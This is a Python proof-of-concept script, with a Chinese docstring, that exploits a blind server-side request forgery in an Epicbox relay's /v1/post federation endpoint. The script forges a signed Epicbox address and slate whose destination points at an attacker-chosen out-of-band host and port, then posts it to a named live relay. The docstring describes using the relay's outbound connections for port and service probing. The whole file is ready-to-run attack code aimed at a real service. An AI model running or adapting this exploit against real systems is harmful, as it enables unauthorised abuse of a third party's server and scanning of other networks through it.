#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
Epicbox relay /v1/post 联邦转发 SSRF 复现（盲，目标开启证书校验）

依赖:
  pip install ecdsa base58

原理:
  - 自生成 secp256k1 密钥，构造 Epicbox 地址：
        payload = version_bytes + compressed_pubkey
        address = base58check(payload) = base58(payload + sha256d(payload)[:4])
  - 构造 slate JSON，把 destination.domain / destination.port 指向我们控制的监听端
  - 对 JSON 原文做 ECDSA(secp256k1, SHA256) 签名，DER 编码、低 S 归一化
  - POST /v1/post  {from, to: "<addr>@<host>:<port>", str: <json>, signature: <der-hex>}

判据:
  - 响应 {"forwarded":true,"ok":true}
  - 监听端收到 relay 出口 IP 的 TCP 连接，首字节 0x16 0x03 0x01（TLS ClientHello）
  - 服务端做证书校验，所以看不到 HTTP 响应 => 盲 SSRF（端口/服务探测、带外回连）
"""
import argparse
import hashlib
import json
import urllib.request

import base58
from ecdsa import SECP256k1, SigningKey, util
from ecdsa.util import sigencode_der

BASE = "https://epicbox.nonkyc.io"
PATH = "/v1/post"


def sha256d(b: bytes) -> bytes:
    return hashlib.sha256(hashlib.sha256(b).digest()).digest()


def make_address(sk: SigningKey, version_bytes=(1, 0)) -> str:
    pub = sk.get_verifying_key().to_string("compressed")  # 33 bytes
    payload = bytes(version_bytes) + pub
    return base58.b58encode(payload + sha256d(payload)[:4]).decode()


def sign_msg(sk: SigningKey, msg: str) -> str:
    # 低 S 归一化 + DER 编码
    der = sk.sign_deterministic(
        msg.encode(), hashfunc=hashlib.sha256, sigencode=sigencode_der
    )
    r, s = util.sigdecode_der(der, SECP256k1.order)
    if s > SECP256k1.order // 2:
        s = SECP256k1.order - s
    return util.sigencode_der(r, s, SECP256k1.order).hex()


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--oob-host", required=True)
    ap.add_argument("--oob-port", type=int, required=True)
    ap.add_argument("--base", default=BASE)
    args = ap.parse_args()

    sk = SigningKey.generate(curve=SECP256k1)
    addr = make_address(sk)
    print("[*] self address:", addr)

    slate = {
        "destination": {
            "public_key": addr,
            "domain": args.oob_host,
            "port": args.oob_port,
            "version_bytes": [1, 0],
        },
        "encrypted_message": "00",
        "salt": "00",
        "nonce": "00",
    }
    msg = json.dumps(slate, separators=(",", ":"))
    sig = sign_msg(sk, msg)

    body = {
        "from": addr,
        "to": f"{addr}@{args.oob_host}:{args.oob_port}",
        "str": msg,
        "signature": sig,
    }
    data = json.dumps(body).encode()
    req = urllib.request.Request(
        args.base.rstrip("/") + PATH,
        data=data,
        headers={"Content-Type": "application/json", "User-Agent": "curl/8.18.0"},
        method="POST",
    )
    with urllib.request.urlopen(req, timeout=30) as r:
        print("[*] HTTP", r.status)
        print(r.read().decode("utf-8", "replace"))


if __name__ == "__main__":
    main()